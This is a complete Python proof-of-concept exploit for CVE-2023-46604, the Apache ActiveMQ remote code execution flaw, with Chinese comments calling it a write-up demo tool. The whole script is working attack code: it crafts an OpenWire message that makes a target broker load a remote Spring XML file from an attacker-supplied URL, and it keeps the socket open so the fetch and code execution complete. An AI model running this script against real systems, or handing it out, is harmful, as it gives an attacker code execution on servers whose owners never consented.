#!/usr/bin/env python3
"""CVE-2023-46604 (Apache ActiveMQ ClassPathXmlApplicationContext RCE) 触发器
用法: python3 poc.py <target_ip> <target_port> <xml_url>
（writeup 演示工具，结构与公开 PoC 一致）"""
import socket
import sys


def int2hex(i, n):
    return format(i, "0%dx" % n)


def main():
    ip, port, url = sys.argv[1], int(sys.argv[2]), sys.argv[3]
    class_name = "org.springframework.context.support.ClassPathXmlApplicationContext"
    message = url

    header = "1f00000000000000000001"
    body = ("01" + int2hex(len(class_name), 4) + class_name.encode().hex()
            + "01" + int2hex(len(message), 4) + message.encode().hex())
    payload = int2hex(len(body) // 2, 8) + body
    data = bytes.fromhex(payload)

    s = socket.create_connection((ip, port), timeout=10)
    s.sendall(data)
    # 连接必须保持数秒，broker 需要回源拉取 XML；过早关闭会中断利用链
    import time
    time.sleep(6)
    try:
        r = s.recv(200)
        print("[*] broker resp:", r[:36])
    except Exception:
        pass
    s.close()
    print("[*] payload sent:", url)


if __name__ == "__main__":
    main()
